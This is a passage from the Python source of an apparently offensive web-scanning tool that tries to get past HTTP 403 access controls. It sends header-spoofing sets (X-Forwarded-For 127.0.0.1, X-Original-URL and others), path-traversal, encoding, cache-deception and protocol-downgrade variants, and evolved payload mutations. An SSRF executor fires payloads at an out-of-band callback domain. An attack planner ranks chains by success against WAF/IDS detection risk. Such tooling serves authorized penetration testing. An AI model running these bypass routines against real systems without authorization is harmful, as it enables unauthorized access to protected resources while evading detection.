        print("     What: statistically compares each header trick's response to the")
        print("           baseline to PREDICT which are likely to bypass the block.")
        print("           These are predictions (confirmed later in Phase 5), not hits.")

        # Test suite combining multiple bypass vectors
        advanced_tests = [
            {'name': 'Referer Same-Origin', 'headers': {'Referer': f"{self.parsed_url.scheme}://{self.parsed_url.netloc}/"}},
            {'name': 'Origin Null (Sandboxed)', 'headers': {'Origin': 'null'}},
            {'name': 'X-Forwarded-For Internal', 'headers': {'X-Forwarded-For': '127.0.0.1'}},
            {'name': 'X-Original-URL Bypass', 'headers': {'X-Original-URL': self.parsed_url.path}},
            {'name': 'X-HTTP-Method-Override', 'headers': {'X-HTTP-Method-Override': 'GET'}, 'method': 'POST'},
            {'name': 'Accept JSON Format', 'headers': {'Accept': 'application/json'}},
            {'name': 'Sec-Fetch-Site Same-Origin', 'headers': {'Sec-Fetch-Site': 'same-origin', 'Sec-Fetch-Mode': 'navigate'}},
        ]

        for test in advanced_tests:
            try:
                self.rate_limiter.wait()

                method = test.get('method', 'GET')
                response = self.session.request(
                    method=method,
                    url=self.forbidden_endpoint,
                    headers=test['headers'],
                    timeout=10,
                    allow_redirects=False
                )

                # Perform advanced statistical analysis
                analysis = self.differential_analyzer.analyze_response_differential(
                    response,
                    test['name'],
                    test
                )

                # Check if Bayesian inference suggests bypass
                if analysis['is_bypass']:
                    self.discrepancies.append({
                        'type': 'Advanced Statistical Bypass',
                        'test_name': test['name'],
                        'headers': test['headers'],
                        'response_code': response.status_code,
                        'bayesian_probability': analysis['bayesian_probability'],
                        'confidence_level': analysis['confidence_level'],
                        'severity': 'CRITICAL' if analysis['bayesian_probability'] > 0.85 else 'HIGH',
                        'evidence': analysis['summary'],
                        'detailed_findings': analysis['findings'],
                        'bayesian_explanation': analysis['bayesian_explanation']
                    })

                    print(f"    [~] 🔮 LIKELY BYPASS (predicted): {test['name']}")
                    print(f"        Likelihood : {analysis['bayesian_probability']:.0%}  "
                          f"(statistical estimate — not yet confirmed)")
                    print(f"        Confidence : {analysis['confidence_level']}  "
                          f"(how reliable that estimate is)")

                elif analysis['findings']:
                    # Interesting differential even if not a predicted bypass
                    print(f"    [·] Minor differential: {test['name']} "
                          f"({len(analysis['findings'])} small anomalies, probably not a bypass)")

            except Exception:
                # best-effort: il fallimento di una singola sonda di rete non deve interrompere la scansione
                pass

    def test_semantic_bypass_discovery(self):
        """
        🧬 ADVANCED: Semantic error analysis with evolutionary payload generation.

        Revolutionary technique combining:
        - NLP-inspired error classification
        - Evolutionary algorithms for mutation
        - Fuzzy logic for pattern matching
        - Attack vector ontology
        """
        if not self.advanced_enabled or not self.semantic_engine:
            return

        print("\n  🧬 Testing Semantic Bypass Discovery...")
        print("     What: reads the 403 page to guess WHY access is denied, then evolves")
        print("           payload mutations over several 'generations', keeping what works.")

        # Get baseline error for semantic analysis
        try:
            baseline_response = self.session.get(
                self.forbidden_endpoint,
                timeout=10,
                allow_redirects=False
            )

            # Classify error semantically
            semantic_analysis = self.semantic_engine.analyze_response_semantics(
                baseline_response.text,
                dict(baseline_response.headers),
                baseline_response.status_code
            )

            primary_cls = semantic_analysis['classification']['primary_classification']
            cls_type = primary_cls['type'] if primary_cls else 'Unknown'
            cls_confidence = primary_cls['confidence'] if primary_cls else 0.0
            bypassability = semantic_analysis['is_bypassable']
            vectors = semantic_analysis['suggested_vectors']

            print(f"     Status Code    : {baseline_response.status_code}")
            print(f"     Classification : {cls_type} ({cls_confidence:.0%})"
                  f"   ← what kind of block this looks like")
            print(f"     Bypassability  : {bypassability:.2%} "
                  f"{'[high]' if bypassability >= 0.60 else '[medium]' if bypassability >= 0.40 else '[low]'}"
                  f"   ← estimated chance it can be bypassed")
            print(f"     Attack Vectors : {', '.join([v.value for v in vectors[:3]]) if vectors else 'none suggested'}"
                  f"   ← where to try next (path/method/header)")

            # Generate evolved bypass payloads — 5 generazioni con feedback reale.
            # Il loop è nel chiamante, non nell'engine (max_generations=1 per chiamata).
            # fitness_scores vengono aggiornati dopo ogni generazione dai risultati reali.
            if vectors:
                print("\n     Generating evolved bypass mutations (5 generations)...")
                print("       legend: [!] bypassed · [-] blocked · "
                      "[?] error (target refused/timeout, not a tool bug)")

                base_path = self.parsed_url.path
                # fitness_scores: {payload: score} — alimenta la generazione successiva
                fitness_scores: dict = {}
                hits = 0
                all_tested: set = set()

                for gen in range(1, 6):
                    # Converti fitness_scores nel formato atteso da generate_evolved_bypasses
                    previous_results = [
                        {'payload': p, 'differential_score': s}
                        for p, s in fitness_scores.items()
                    ]
                    evolved_candidates = self.semantic_engine.generate_evolved_bypasses(
                        base_path,
                        previous_results=previous_results if previous_results else None,
                        max_generations=1
                    )

                    # Selezione diversa: almeno 1 per operatore, fino a 15 totali
                    seen_operators: set = set()
                    diverse_candidates = []
                    for c in evolved_candidates:
                        if c['operator'] not in seen_operators:
                            diverse_candidates.append(c)
                            seen_operators.add(c['operator'])
                    for c in evolved_candidates:
                        if len(diverse_candidates) >= 15:
                            break
                        if c not in diverse_candidates:
                            diverse_candidates.append(c)

                    # Filtra già testati
                    diverse_candidates = [
                        c for c in diverse_candidates
                        if c['payload'] not in all_tested
                    ]

                    if not diverse_candidates:
                        print(f"     Gen {gen}: no new candidates, stopping early")
                        break

                    print(f"     Gen {gen}: {len(diverse_candidates)} candidates "
                          f"(ops: {', '.join(sorted(seen_operators))})\n")

                    gen_fitness: dict = {}
                    # Issue #101: ConnectionError / Timeout happen on every
                    # candidate in a generation when the TARGET is rejecting
                    # us at IP/network level (not a tool bug). We now collect
                    # them and emit ONE consolidated line per generation
                    # instead of spamming "[?] op=X → connection error" for
                    # each candidate.
                    gen_errors_by_type: dict = {}

                    for idx, candidate in enumerate(diverse_candidates, 1):
                        self.rate_limiter.wait()

                        test_path = candidate['payload']
                        op = candidate['operator']
                        gen = candidate['generation']

                        # Percent-encode raw control characters e non-ASCII per evitare
                        # InvalidURL. Caratteri legali nel path HTTP (RFC 3986 §3.3) left
                        # alone; tutto il resto viene codificato come %XX.
                        try:
                            encoded_path = urllib.parse.quote(
                                test_path,
                                safe="/:@!$&'()*+,;=-._%~"  # keep pct-encoded seqs intact
                            )
                        except Exception:
                            print(f"     [?] [{idx}/{len(diverse_candidates)}] op={op} → invalid mutation (skipped)")
                            gen_fitness[test_path] = 0.0
                            all_tested.add(candidate['payload'])
                            continue

                        test_url = f"{self.parsed_url.scheme}://{self.parsed_url.netloc}{encoded_path}"

                        try:
                            response = self.session.get(test_url, timeout=5, allow_redirects=False)
                            status = response.status_code

                            if status not in [401, 403, 404, 429]:
                                hits += 1
                                # Fitness: 1.0 se 2xx, 0.3 se discrepancy non confermata
                                gen_fitness[test_path] = (
                                    1.0 if status in range(200, 207) else 0.3
                                )
                                self.discrepancies.append({
                                    'type': 'Semantic Evolutionary Bypass',
                                    'mutation_operator': op,
                                    'generation': gen,
                                    'original_payload': base_path,
                                    'evolved_payload': test_path,
                                    'forbidden_url': self.forbidden_endpoint,
                                    'url': test_url,
                                    'response_code': status,
                                    'severity': 'HIGH' if status == 200 else 'MEDIUM',
                                    'source': 'advanced',
                                    'evidence': f"Evolved payload bypassed via {op}"
                                })
                                print(f"    [!] 🧬 Bypass [{idx}/{len(diverse_candidates)}] op={op} gen={gen} → HTTP {status}")
                                print(f"        Payload: {test_path[:80]}")

                                # Confirm with IntelligentBypassValidator
                                validation = self._confirm_chain_hit(
                                    url=test_url,
                                    headers={},
                                    method='GET',
                                    technique_name=f'Semantic/{op}',
                                    category='path',
                                    initial_status=status
                                )
                                conf = validation['confidence']
                                prob = validation.get('probability', 0.0)
                                if validation['confirmed']:
                                    print(f"    [✔] Validation: {conf} ({prob:.0%})"
                                          f"  via {validation.get('strategy', '?')}")
                                    self.discrepancies[-1]['severity'] = 'CRITICAL'
                                    self.discrepancies[-1]['validated'] = True
                                    self.discrepancies[-1]['validation_confidence'] = conf
                                    gen_fitness[test_path] = 1.0
                                else:
                                    print(f"    [?] Validation: {conf} ({prob:.0%})"
                                          f"  — discrepancy, not confirmed bypass")
                                    self.discrepancies[-1]['validated'] = False
                                    self.discrepancies[-1]['validation_confidence'] = conf

                                # Learn from success
                                self.semantic_engine.learn_from_success(
                                    vectors[0],
                                    test_path,
                                    {'differential_score': validation.get('probability', 1.0)}
                                )
                            else:
                                # Bloccato: fitness 0.0
                                gen_fitness[test_path] = 0.0
                                print(f"     [-] [{idx}/{len(diverse_candidates)}] op={op} → HTTP {status} (blocked)")

                        except requests.exceptions.InvalidURL as exc:
                            print(f"     [?] [{idx}/{len(diverse_candidates)}] op={op} → invalid URL ({exc})")
                            gen_fitness[test_path] = 0.0
                        except (requests.exceptions.ConnectionError,
                                requests.exceptions.Timeout) as exc:
                            # Issue #101: accumulate, emit consolidated line
                            # at end of generation instead of per-candidate.
                            etype = type(exc).__name__
                            gen_errors_by_type[etype] = gen_errors_by_type.get(etype, 0) + 1
                            gen_fitness[test_path] = 0.0
                        except Exception as exc:
                            etype = type(exc).__name__
                            gen_errors_by_type[etype] = gen_errors_by_type.get(etype, 0) + 1
                            gen_fitness[test_path] = 0.0

                        all_tested.add(candidate['payload'])

                    # Fitness score per questa generazione
                    all_tested.add(candidate['payload'])

                    # Aggiorna fitness_scores per la prossima generazione
                    fitness_scores.update(gen_fitness)
                    # Issue #101: consolidated error summary for the gen.
                    if gen_errors_by_type:
                        total_errs = sum(gen_errors_by_type.values())
                        breakdown = ', '.join(
                            f"{n}×{c}" for n, c in sorted(gen_errors_by_type.items())
                        )
                        hint = ''
                        if total_errs == len(diverse_candidates):
                            hint = ' — likely IP-level blocking, not payload-related'
                        print(f"     Gen {gen}: {total_errs}/{len(diverse_candidates)} "
                              f"mutations errored ({breakdown}){hint}")
                    print(f"     Gen {gen} fitness update: {len(gen_fitness)} scored")

                print(f"\n     🧬 Semantic scan complete: {hits} bypass(es) found "
                      f"across 5 generations")
                # Issue #101: actionable verdict instead of leaving the user
                # to guess what "0 found" means.
                if hits == 0:
                    print(f"        Verdict: the block is NOT payload-shaped — payload")
                    print(f"                 mutation did not find any bypass. If the")
                    print(f"                 target is in scope, try credentials, a")
                    print(f"                 different source IP, or move on to the crawler.")

        except Exception as e:
            print(f"     ⚠️  Semantic analysis error: {str(e)}")

    def test_graph_optimized_attack_chain(self):
        """
        🎯 ADVANCED: Graph-theoretical attack chain optimization.

        Revolutionary technique combining:
        - A* search for optimal path finding
        - Game theory for strategy optimization
        - Dynamic programming for memoization
        - Nash equilibrium for technique mixing
        """
        if not self.advanced_enabled or not self.attack_planner:
            return

        print("\n  🎯 Testing Graph-Optimized Attack Chains...")
        print("     What: searches a graph of known bypass techniques for a multi-step")
        print("           chain with the best success/detection trade-off, then runs it.")
        print("     [A* Search + Game Theory + Nash Equilibrium]")

        # Plan optimal attack sequence
        attack_plan = self.attack_planner.plan_attack_sequence()

        if not attack_plan['success']:
            print(f"     ⚠️  No viable attack path found")
            return

        details = attack_plan['optimal_path_details']
        ev = details['expected_value']
        ev_label = 'high' if ev >= 20 else 'medium' if ev >= 8 else 'low'

        # Executors available for techniques; nodes without one are planning-only
        # (milestones such as the baseline/goal, or techniques not yet implemented).
        technique_mapping = {
            'Header Manipulation': self._execute_header_manipulation,
            'Path Traversal': self._execute_path_traversal,
            'HTTP Method Override': self._execute_method_override,
            'Encoding Evasion': self._execute_encoding_evasion,
            'Referer/Origin Spoofing': self._execute_referer_spoofing,
            'SSRF Exploitation': self._execute_ssrf,
            'Cache Poisoning': self._execute_cache_poisoning,
            'Protocol Downgrade': self._execute_protocol_downgrade,
        }

        print(f"\n     📊 Optimal Attack Plan Generated:")
        print(f"        Path Length      : {len(attack_plan['optimal_path'])} techniques")
        print(f"        Success Prob.    : {details['success_probability']:.2%}   (chance the whole chain works)")
        print(f"        Detection Risk   : {details['detection_risk']:.2%}   (chance a WAF/IDS flags it)")
        print(f"        Expected Value   : {ev:.2f} [{ev_label}]   (payoff: P(success)×100 − P(detect)×cost)")

        print(f"\n     🔗 Attack Chain  (p = step success, risk = step detection):")
        last_idx = len(details['techniques'])
        for i, technique_name in enumerate(details['techniques'], 1):
            node_id = attack_plan['optimal_path'][i - 1]
            node = self.attack_planner.graph.nodes[node_id]
            if i == 1 or i == last_idx:
                tag = '⟨milestone⟩'
            elif technique_name in technique_mapping:
                tag = '⟨executable⟩'
            else:
                tag = '⟨informational — no executor yet⟩'
            print(f"        {i}. {technique_name}"
                  f"  (p={node.success_probability:.0%}, risk={node.detection_risk:.0%})  {tag}")

        # Execute techniques from attack plan
        print(f"\n     Executing optimal attack chain  "
              f"([✓] success · [✗] failed · [~] not executed · [✔]/[?] validation)...")

        execution_feedback = {}

        # Pre-compute stack_sig once for outcome recording (TASK 5.1)
        _exec_stack_sig = _build_stack_signature(
            self.stack_analyzer.stack.get('layers', [])
        )

        for technique_id in attack_plan['optimal_path'][1:-1]:  # Skip start and end nodes
            node = self.attack_planner.graph.nodes[technique_id]
            technique_name = node.name

            if technique_name in technique_mapping:
                try:
                    result = technique_mapping[technique_name]()
                    execution_feedback[technique_id] = result

                    # Record outcome in SQLite learning DB (TASK 5.1)
                    if self.learning_db and self.scan_id is not None:
                        try:
                            self.learning_db.record_technique_outcome(
                                scan_id=self.scan_id,
                                technique_id=technique_id,
                                stack_sig=_exec_stack_sig,
                                success=bool(result.get('success')),
                            )
                        except Exception:
                            pass

                    if result.get('success') and result.get('ssrf'):
                        # OOB-confirmed SSRF: recorded as its own CRITICAL finding;
                        # no HTTP re-confirmation (the proof is the out-of-band call).
                        print(f"    [✓] {technique_name}: CONFIRMED via OOB "
                              f"({result.get('method')}, callback from "
                              f"{result.get('oob_remote', '?')})")
                        self.discrepancies.append({
                            'type': 'SSRF (OOB confirmed)',
                            'technique': technique_name,
                            'forbidden_url': self.forbidden_endpoint,
                            'url': result.get('url'),
                            'oob_domain': result.get('oob_domain'),
                            'response_code': 'OOB',
                            'severity': 'CRITICAL',
                            'source': 'advanced',
                            'is_confirmed_bypass': True,
                            'evidence': f"OOB {result.get('method')} callback to {result.get('oob_domain')}",
                        })
                        continue

                    if result.get('success'):
                        method_detail = result.get('method', '')
                        status = result.get('status_code', '')
                        print(f"    [✓] {technique_name}: Success"
                              f"  (HTTP {status}, via {method_detail})")

                        # Registra come discrepancy — alimenta BypassGenerator
                        headers_used = {k: v for k, v in (result.get('headers_used') or {}).items()} \
                            if isinstance(result.get('headers_used'), dict) else {}
                        url_used = result.get('url', self.forbidden_endpoint)
                        self.discrepancies.append({
                            'type': 'Graph Optimized Bypass',
                            'technique': technique_name,
                            'forbidden_url': self.forbidden_endpoint,
                            'url': url_used,
                            'headers': headers_used,
                            'method': 'GET',
                            'response_code': status,
                            'severity': 'HIGH',
                            'source': 'advanced',
                            'evidence': f'Graph A* path: {technique_name} success'
                        })

                        # Confirm hit with IntelligentBypassValidator
                        node_category = node.category.name.lower()
                        validation = self._confirm_chain_hit(
                            url=url_used,
                            headers=headers_used,
                            method='GET',
                            technique_name=technique_name,
                            category=node_category,
                            initial_status=status
                        )
                        conf = validation['confidence']
                        prob = validation.get('probability', 0.0)
                        if validation['confirmed']:
                            print(f"    [✔] Validation: {conf} ({prob:.0%})"
                                  f"  via {validation.get('strategy', '?')}")
                        else:
                            print(f"    [?] Validation: {conf} ({prob:.0%})"
                                  f"  — not confirmed as real bypass")
                    else:
                        if result.get('skipped'):
                            print(f"    [~] {technique_name}: skipped — {result.get('reason', '')}")
                        else:
                            attempts = result.get('attempts', '?')
                            print(f"    [✗] {technique_name}: Failed  ({attempts} attempts)")

                except Exception as e:
                    execution_feedback[technique_id] = {'success': False, 'error': str(e)}
                    print(f"    [✗] {technique_name}: Error — {str(e)}")
            else:
                # Safety net: a graph node with no executor is treated as an
                # informational/planning-only step. All current attack techniques
                # have executors; this only fires if a new node is added later.
                # Reported clearly instead of a cryptic "skipped"; adaptive
                # replanning still updates its probability from the lack of data.
                print(f"    [~] {technique_name}: informational step — no executor implemented yet, not run")

        # Adaptive replanning based on feedback
        if execution_feedback:
            print(f"\n     🔄 Adaptive Replanning...")
            adapted_plan = self.attack_planner.execute_plan_with_adaptation(
                attack_plan,
                execution_feedback
            )

            adapted_details = adapted_plan['optimal_path_details']
            if adapted_plan['optimal_path'] != attack_plan['optimal_path']:
                new_chain = ' → '.join(adapted_details['techniques'])
                print(f"        Path changed  : {new_chain}")
                print(f"        New success p.: {adapted_details['success_probability']:.2%}")
                print(f"        New det. risk : {adapted_details['detection_risk']:.2%}")
            else:
                print(f"        Path unchanged — probabilities updated from execution feedback")
                print(f"        Success p.: {details['success_probability']:.2%}"
                      f" → {adapted_details['success_probability']:.2%}")
                print(f"        Det. risk : {details['detection_risk']:.2%}"
                      f" → {adapted_details['detection_risk']:.2%}")

            # Issue #101: actionable verdict for the whole chain execution.
            new_success = adapted_details['success_probability']
            successful_steps = sum(
                1 for fb in execution_feedback.values() if fb.get('success')
            )
            if successful_steps == 0:
                print(f"        Verdict: chain failed — no step convergent at this target")
                print(f"                 with current primitives. If chasing a known")
                print(f"                 vulnerability, confirm it manually; otherwise")
                print(f"                 move on to the crawler phase.")
            elif new_success < 0.10:
                print(f"        Verdict: residual success < 10% — chain not actionable;")
                print(f"                 further A* re-planning will not help.")

    @staticmethod
    def _cache_deception_urls(forbidden_url: str) -> List[str]:
        """Cache-deception path variants: trick a caching layer into serving or
        caching the protected resource as if it were a static file."""
        base = (forbidden_url or '').rstrip('/')
        variants = []
        for ext in ('.css', '.js', '.png', '.ico'):
            variants.append(f"{base}/nonexistent{ext}")   # path confusion
            variants.append(f"{base}%2f%2e%2e%2fx{ext}")  # traversal-ish suffix
            variants.append(f"{base};x{ext}")             # matrix parameter
            variants.append(f"{base}%00x{ext}")           # null-byte suffix
        variants.append(f"{base}/..%2f")                  # normalization
        return variants

    def _execute_cache_poisoning(self) -> Dict:
        """Attempt cache deception against the forbidden endpoint; success if a
        variant returns a non-blocked, non-404 status (the cache served it)."""
        attempts = 0
        for url in self._cache_deception_urls(self.forbidden_endpoint):
            attempts += 1
            try:
                self.rate_limiter.wait()
                r = self.session.get(url, timeout=5)
                if r.status_code not in [401, 403, 404, 429]:
                    return {'success': True, 'status_code': r.status_code,
                            'method': 'cache_deception', 'url': url}
            except Exception:
                continue
        return {'success': False, 'status_code': 403, 'attempts': attempts,
                'message': 'All cache-poisoning attempts failed'}

    @staticmethod
    def _protocol_downgrade_probes(forbidden_url: str) -> List[Dict]:
        """Scheme- and header-based protocol-confusion probes (HTTP/1.0 is tried
        separately in the executor)."""
        pu = urlparse(forbidden_url)
        other = 'http' if pu.scheme == 'https' else 'https'
        probes: List[Dict] = [
            {'url': pu._replace(scheme=other).geturl(), 'headers': {}, 'label': f'scheme:{other}'},
        ]
        for hs in (
            {'X-Forwarded-Proto': 'http'},
            {'X-Forwarded-Scheme': 'http'},
            {'X-Forwarded-SSL': 'off'},
            {'X-Forwarded-Port': '80'},
            {'Upgrade-Insecure-Requests': '0', 'Connection': 'close'},
        ):
            probes.append({'url': forbidden_url, 'headers': hs,
                           'label': 'header:' + ','.join(hs)})
        return probes

    @staticmethod
    def _try_http10(url: str) -> Optional[int]:
        """Best-effort HTTP/1.0 GET (stdlib only); returns the status code."""
        import http.client
        import ssl
        pu = urlparse(url)
        host = pu.hostname
        port = pu.port or (443 if pu.scheme == 'https' else 80)
        path = pu.path or '/'
        if pu.query:
            path += '?' + pu.query
        if pu.scheme == 'https':
            conn = http.client.HTTPSConnection(
                host, port, timeout=5, context=ssl._create_unverified_context())
        else:
            conn = http.client.HTTPConnection(host, port, timeout=5)
        conn._http_vsn = 10
        conn._http_vsn_str = 'HTTP/1.0'
        try:
            conn.request('GET', path, headers={'Host': host})
            return conn.getresponse().status
        finally:
            conn.close()

    def _execute_protocol_downgrade(self) -> Dict:
        """Attempt protocol downgrade/confusion against the forbidden endpoint."""
        attempts = 0
        for probe in self._protocol_downgrade_probes(self.forbidden_endpoint):
            attempts += 1
            try:
                self.rate_limiter.wait()
                r = self.session.get(probe['url'], headers=probe['headers'], timeout=5)
                if r.status_code not in [401, 403, 429]:
                    return {'success': True, 'status_code': r.status_code,
                            'method': 'protocol_downgrade', 'variant': probe['label'],
                            'headers_used': probe['headers'], 'url': probe['url']}
            except Exception:
                continue
        # HTTP/1.0 downgrade (best-effort)
        try:
            self.rate_limiter.wait()
            code = self._try_http10(self.forbidden_endpoint)
            attempts += 1
            if code is not None and code not in [401, 403, 429]:
                return {'success': True, 'status_code': code,
                        'method': 'http10_downgrade', 'url': self.forbidden_endpoint}
        except Exception:
            pass
        return {'success': False, 'status_code': 403, 'attempts': attempts,
                'message': 'All protocol-downgrade attempts failed'}

    # Seconds to wait for an OOB callback after sending SSRF payloads.
    SSRF_OOB_WAIT = 6.0

    def _get_oob_provider(self):
        """Return the OOB provider, creating a default (interactsh) one lazily.
        Tests inject a fake by setting ``self.oob_provider`` beforehand."""
        provider = getattr(self, 'oob_provider', None)
        if provider is None:
            provider = get_default_oob_provider(getattr(self, 'oob_server', None))
            self.oob_provider = provider
        return provider

    def _execute_ssrf(self) -> Dict:
        """Executor for the 'SSRF Exploitation' graph node: send SSRF probes that
        point at an OOB domain and confirm the vuln if a callback arrives.

        Requires an OOB provider (interactsh-client). Without one it reports
        unavailability instead of silently doing nothing.

        Opt-in: SSRF OOB testing fires ~30 requests + an OOB poll on every scan,
        which is wasteful when there is no SSRF sink, so it is disabled unless the
        operator enables it (--enable-ssrf)."""
        if not getattr(self, 'ssrf_enabled', False):
            return {'success': False, 'skipped': True,
                    'reason': 'SSRF OOB test disabled (enable with --enable-ssrf)'}
        provider = self._get_oob_provider()
        if provider is None or not provider.available:
            return {'success': False, 'attempts': 0,
                    'reason': 'OOB provider unavailable (interactsh-client not installed)'}

        domain = provider.register()
        if not domain:
            return {'success': False, 'attempts': 0, 'reason': 'OOB registration failed'}

        try:
            correlation = domain.split('.')[0].lower()
            target = self.forbidden_endpoint or self.target_url
            payloads = build_ssrf_payloads(target, domain)
            for p in payloads:
                try:
                    self.rate_limiter.wait()
                    self.session.get(p['url'], headers=p.get('headers', {}), timeout=10)
                except Exception:
                    continue

            interactions = provider.poll(wait=self.SSRF_OOB_WAIT)
            hits = [i for i in interactions if correlation in (i.full_id or '').lower()]
            if hits:
                hit = hits[0]
                return {
                    'success': True,
                    'ssrf': True,
                    'status_code': 'OOB',
                    'method': f'oob_ssrf:{hit.protocol}',
                    'oob_domain': domain,
                    'oob_remote': hit.remote_address,
                    'url': target,
                    'headers_used': {},
                }
            return {'success': False, 'attempts': len(payloads)}
        finally:
            provider.close()

    def _confirm_chain_hit(self, url: str, headers: Dict, method: str,
                           technique_name: str, category: str,
                           initial_status: int) -> Dict:
        """
        Confirm a chain hit using IntelligentBypassValidator.

        Called after any technique executor or semantic bypass reports a
        non-blocked status. Uses multi-strategy Bayesian validation to
        distinguish real bypasses from flukes/redirects/soft-blocks.

        Args:
            url: The URL that produced the hit
            headers: Headers used in the successful request
            method: HTTP method used
            technique_name: Human-readable technique name
            category: Attack category ('header', 'path', 'method', etc.)
            initial_status: Status code from the original hit

        Returns:
            Dict with 'confirmed' (bool), 'confidence' (str), 'probability' (float)
        """
        if not self.intelligent_validator:
            # Fallback: trust the initial status as-is
            return {
                'confirmed': initial_status in range(200, 300),
                'confidence': 'UNKNOWN',
                'probability': 0.0,
                'note': 'IntelligentBypassValidator not available'
            }

        bypass_dict = {
            'metadata': {
                'bypass_type': technique_name,
                'confidence': 0.6,   # neutral prior; validator will update it
                'category': category,
                'bypass_id': f'chain_{technique_name.lower().replace(" ", "_")}'
            },
            'request': {
                'url': url,
                'method': method,
                'headers': headers
            }
        }

        result = self.intelligent_validator._validate_bypass_intelligent(
            bypass_dict, bypass_dict['metadata']['bypass_id']
        )

        return {
            'confirmed': result.validated,
            'confidence': result.validation_confidence.value,
            'probability': result.validation_probability,
            'attempts': result.attempts,
            'strategy': result.successful_strategy,
            'verdict': result.final_verdict
        }

    # Helper methods for graph attack chain execution
    def _execute_header_manipulation(self) -> Dict:
        """
        Execute header manipulation technique using discovered discrepancies

        Strategy:
        1. Use headers from discovered "Header Confusion Bypass" discrepancies
        2. Try multiple successful header combinations
        3. Fallback to common bypass headers if no discrepancies found
        """
        # First, try headers from discovered discrepancies (most likely to work)
        header_discrepancies = [
            d for d in self.discrepancies
            if d.get('type') in ['Header Confusion Bypass', 'Header Confusion Leak']
        ]

        if header_discrepancies:
            # Sort by severity (CRITICAL > HIGH > MEDIUM)
            severity_order = {'CRITICAL': 0, 'HIGH': 1, 'MEDIUM': 2, 'LOW': 3}
            header_discrepancies.sort(
                key=lambda x: severity_order.get(x.get('severity', 'LOW'), 99)
            )

            # Try up to 3 most promising header combinations from discrepancies
            for discrepancy in header_discrepancies[:3]:
                try:
                    self.rate_limiter.wait()

                    headers = discrepancy.get('headers', {})
                    if not headers:
                        continue

                    response = self.session.get(
                        self.forbidden_endpoint,
                        headers=headers,
                        timeout=5
                    )

                    # Success if not blocked
                    if response.status_code not in [401, 403, 429]:
                        return {
                            'success': True,
                            'status_code': response.status_code,
                            'method': 'discrepancy_headers',
                            'headers_used': list(headers.keys())
                        }

                except Exception:
                    continue

        # Fallback: Try common bypass header combinations if discrepancies didn't work
        common_bypass_headers = [
            # IP Spoofing Headers (high success rate)
            {
                'X-Forwarded-For': '127.0.0.1',
                'X-Real-IP': '127.0.0.1',
                'X-Client-IP': '127.0.0.1',
                'X-Custom-IP-Authorization': '127.0.0.1'
            },
            # Path Rewrite Headers
            {
                'X-Original-URL': '/',
                'X-Rewrite-URL': '/',
                'X-Custom-IP-Authorization': '127.0.0.1'
            },
            # Host Override Headers
            {
                'X-Host': 'localhost',
                'X-Forwarded-Host': 'localhost',
                'X-Forwarded-Server': 'localhost'
            },
            # Protocol Confusion
            {
                'X-Forwarded-Proto': 'https',
                'X-Forwarded-Scheme': 'https',
                'Front-End-Https': 'on'
            },
            # Combined approach (most comprehensive)
            {
                'X-Forwarded-For': '127.0.0.1',
                'X-Original-URL': '/',
                'X-Rewrite-URL': '/',
                'X-Custom-IP-Authorization': '127.0.0.1',
                'X-Forwarded-Proto': 'https'
            }
        ]

        for headers in common_bypass_headers:
            try:
                self.rate_limiter.wait()

                response = self.session.get(
                    self.forbidden_endpoint,
                    headers=headers,
                    timeout=5
                )

                # Success if not blocked
                if response.status_code not in [401, 403, 429]:
                    return {
                        'success': True,
                        'status_code': response.status_code,
                        'method': 'common_bypass',
                        'headers_used': list(headers.keys())
                    }

            except Exception:
                continue

        # All attempts failed
        return {
            'success': False,
            'status_code': 403,
            'attempts': len(header_discrepancies) + len(common_bypass_headers),
            'message': 'All header manipulation attempts failed'
        }

    def _execute_path_traversal(self) -> Dict:
        """
        Execute path traversal technique using discovered discrepancies

        Strategy:
        1. Use path variants from discovered "Path Normalization" discrepancies
        2. Try multiple common path traversal techniques
        3. Fallback to generic path manipulation
        """
        # First, try path variants from discovered discrepancies
        path_discrepancies = [
            d for d in self.discrepancies
            if d.get('type') == 'Path Normalization'
        ]

        if path_discrepancies:
            # Sort by severity
            severity_order = {'CRITICAL': 0, 'HIGH': 1, 'MEDIUM': 2, 'LOW': 3}
            path_discrepancies.sort(
                key=lambda x: severity_order.get(x.get('severity', 'LOW'), 99)
            )

            # Try top 3 discovered path variants
            for discrepancy in path_discrepancies[:3]:
                try:
                    self.rate_limiter.wait()

                    variant = discrepancy.get('variant', '')
                    if not variant:
                        continue

                    # Build URL with the variant that worked
                    test_url = f"{self.parsed_url.scheme}://{self.parsed_url.netloc}{variant}"

                    response = self.session.get(test_url, timeout=5)

                    if response.status_code not in [401, 403, 429]:
                        return {
                            'success': True,
                            'status_code': response.status_code,
                            'method': 'discrepancy_path',
                            'path_used': variant
                        }

                except Exception:
                    continue

        # Fallback: Try common path traversal techniques
        base_path = self.parsed_url.path
        common_path_variants = [
            base_path.replace('/', '//'),           # Double slash
            base_path.replace('/', '/./'),          # Dot segments
            base_path + '/',                        # Trailing slash
            base_path.rstrip('/'),                  # Remove trailing slash
            base_path.replace('/', '/%2e/'),        # Encoded dot
            base_path.replace('/', '/;/'),          # Semicolon bypass
            urllib.parse.quote(base_path, safe=''), # Full URL encoding
            base_path.replace('/', '/%09/'),        # Tab character
        ]

        for variant_path in common_path_variants:
            try:
                self.rate_limiter.wait()

                test_url = f"{self.parsed_url.scheme}://{self.parsed_url.netloc}{variant_path}"
                response = self.session.get(test_url, timeout=5)

                if response.status_code not in [401, 403, 429]:
                    return {
                        'success': True,
                        'status_code': response.status_code,
                        'method': 'common_path_variant',
                        'path_used': variant_path
                    }

            except Exception:
                continue

        # All attempts failed
        return {
            'success': False,
            'status_code': 403,
            'attempts': len(path_discrepancies) + len(common_path_variants),
            'message': 'All path traversal attempts failed'
        }

    def _execute_method_override(self) -> Dict:
        """
        Execute method override technique using discovered discrepancies

        Strategy:
        1. Use methods from discovered "Method Confusion" discrepancies
        2. Try multiple HTTP method override techniques
        3. Fallback to common method override headers
        """
        # First, try methods from discovered discrepancies
        method_discrepancies = [
            d for d in self.discrepancies
            if d.get('type') == 'Method Confusion'
        ]

        if method_discrepancies:
            # Sort by severity
            severity_order = {'CRITICAL': 0, 'HIGH': 1, 'MEDIUM': 2, 'LOW': 3}
            method_discrepancies.sort(
                key=lambda x: severity_order.get(x.get('severity', 'LOW'), 99)
            )

            # Try top 3 discovered methods
            for discrepancy in method_discrepancies[:3]:
                try:
                    self.rate_limiter.wait()

                    method = discrepancy.get('method', 'GET')
                    if not method:
                        continue

                    # Use the method that worked in discrepancy test
                    response = self.session.request(
                        method=method,
                        url=self.forbidden_endpoint,
                        timeout=5
                    )

                    if response.status_code not in [401, 403, 405, 429]:
                        return {
                            'success': True,
                            'status_code': response.status_code,
